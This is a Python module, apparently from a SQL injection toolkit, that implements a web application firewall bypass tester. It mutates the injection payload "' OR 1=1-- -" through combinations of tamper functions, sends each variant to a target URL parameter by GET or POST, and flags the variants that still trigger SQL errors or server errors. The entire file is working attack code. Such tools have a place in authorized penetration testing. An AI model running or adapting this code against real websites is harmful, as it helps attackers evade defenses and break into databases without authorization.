"""
WAF bypass tester — given a known injection point, iterate through tamper
combos and report which mutations still trigger the vulnerability.
"""
import itertools
from wpsqli.payloads.tamper import TAMPERS, apply_tampers


class WAFBypassTester:
    def __init__(self, session, base_payload="' OR 1=1-- -",
                 success_signature="error in your SQL"):
        self.s = session
        self.base_payload = base_payload
        self.success_sig = success_signature.lower()

    def test(self, url, param, method="GET", max_combo=2):
        results = []
        names = list(TAMPERS.keys())
        combos = []
        for r in range(1, max_combo + 1):
            combos.extend(itertools.combinations(names, r))

        for combo in combos:
            mutated = apply_tampers(self.base_payload, list(combo))
            r = self._send(url, param, method, mutated)
            if r is None:
                continue
            triggered = self.success_sig in r.text.lower() or r.status_code == 500
            results.append({
                "tampers": list(combo),
                "payload": mutated,
                "status": r.status_code,
                "triggered": triggered,
                "length": len(r.text),
            })
        return results

    def _send(self, url, param, method, value):
        try:
            if method.upper() == "GET":
                from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse
                u = urlparse(url)
                q = dict(parse_qsl(u.query))
                q[param] = value
                final = urlunparse(u._replace(query=urlencode(q, doseq=True)))
                return self.s.get(final, timeout=self.s.request_timeout)
            return self.s.post(url, data={param: value},
                               timeout=self.s.request_timeout)
        except Exception:
            return None
